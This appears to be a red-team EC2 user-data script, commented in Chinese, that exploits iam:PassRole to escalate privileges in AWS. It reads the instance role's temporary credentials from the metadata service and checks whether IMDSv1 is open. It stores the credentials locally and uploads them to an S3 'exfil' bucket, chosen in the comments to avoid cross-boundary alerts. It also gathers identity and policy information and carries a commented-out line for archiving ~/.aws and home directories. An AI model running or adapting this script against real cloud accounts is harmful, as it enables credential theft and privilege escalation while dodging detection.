#!/usr/bin/env bash
# EC2 user-data —— PassRole 提权载体（B2 路径）
# 作用：实例以目标 instance profile 启动，本脚本把该角色的临时凭据回传
# 部署：aws ec2 run-instances ... --user-data file://04-payloads/userdata.sh
#
# 需要改的变量：
EXFIL_BUCKET="s3://CHANGE-ME-evidence-bucket/creds"   # 回传目标（同一账号内最省事）
TAG="redteam-test"

set -euo pipefail
exec > >(tee -a /var/log/rt-init.log) 2>&1

echo "[*] boot $(date -Is)"

# ---- 等网络就绪
for i in $(seq 1 30); do
  curl -sf -m 2 -o /dev/null http://169.254.169.254/latest/meta-data/ && break
  sleep 2
done

# ---- IMDSv2 token（同时试探 IMDSv1 是否开放，这是独立的加固缺陷）
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600" || true)

imds() {
  if [[ -n "${TOKEN:-}" ]]; then
    curl -s -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254$1"
  else
    curl -s "http://169.254.169.254$1"
  fi
}

V1_OPEN=no
if curl -s -m 2 -o /dev/null -w '%{http_code}' http://169.254.169.254/latest/meta-data/ | grep -q 200; then
  V1_OPEN=yes
fi

ROLE=$(imds /latest/meta-data/iam/security-credentials/ | head -1)
echo "[*] instance profile role: ${ROLE:-none}  IMDSv1_open=$V1_OPEN"

if [[ -n "${ROLE:-}" ]]; then
  CREDS=$(imds "/latest/meta-data/iam/security-credentials/$ROLE")
  IID=$(imds /latest/meta-data/instance-id)

  # ---- 本机留一份（便于 SSH 后直接用）
  mkdir -p /root/.rt
  printf '%s' "$CREDS" > /root/.rt/creds.json
  chmod 600 /root/.rt/creds.json

  # ---- 回传（同一账号内，S3 是最不易触发跨边界告警的通道）
  PAYLOAD=$(printf '{"instance":"%s","role":"%s","imdsv1_open":"%s","captured_at":"%s","creds":%s}' \
    "$IID" "$ROLE" "$V1_OPEN" "$(date -Is)" "$CREDS")
  echo "$PAYLOAD" | aws s3 cp - "${EXFIL_BUCKET}/${IID}-${TAG}.json" --only-show-errors \
    || echo "[!] s3 回传失败，凭据仅留在本机 /root/.rt/creds.json"

  # ---- 顺手收集环境情报（供报告用）
  {
    echo "== identity ==";    aws sts get-caller-identity || true
    echo "== caller policy =="; aws iam list-attached-role-policies --role-name "$ROLE" || true
    echo "== regions ==";     aws ec2 describe-regions --query 'Regions[].RegionName' --output text || true
  } > /root/.rt/intel.txt 2>&1
fi

# ---- 可选：把本机 ~/.aws、.env、kubeconfig 一起打包（视评估范围决定是否开启）
# tar czf /root/.rt/harvest.tgz -C / root/.aws /home 2>/dev/null || true

echo "[*] done $(date -Is)"
